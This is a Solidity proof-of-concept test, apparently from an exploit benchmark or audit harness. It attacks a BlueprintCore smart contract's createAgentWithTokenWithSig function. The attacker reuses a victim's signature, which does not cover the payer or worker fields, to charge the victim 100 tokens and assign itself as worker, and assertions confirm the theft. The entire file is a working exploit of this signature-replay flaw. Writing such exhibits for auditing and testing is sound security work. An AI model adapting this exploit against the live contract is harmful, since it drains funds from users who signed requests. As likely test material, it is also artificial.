// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L03_r1 is ExhibitHarness {
    uint256 internal constant VICTIM_PK = 0xA11CE;
    address internal attacker;
    address internal victim;
    bytes32 internal projectId;
    string internal base64Proposal = "proposal";
    string internal serverURL = "app.crestal.network";

    function exploit() internal override {
        attacker = vm.addr(0xB0B);
        victim = vm.addr(VICTIM_PK);
        projectId = keccak256("exploit-project-l03");

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _setupVictim();
        _registerAttacker();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 beforeBal = mockToken.balanceOf(victim);
        bytes memory sig = _sign();

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, attacker, serverURL, address(mockToken), sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim did not lose tokens");

        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "request not picked up");
        assertEq(worker, attacker, "attacker not assigned as worker");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _registerAttacker() private {
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");
        address[] memory workers = blueprint.getWorkerAddresses();
        bool found;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) found = true;
        }
        assertTrue(found, "attacker not registered as worker");
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
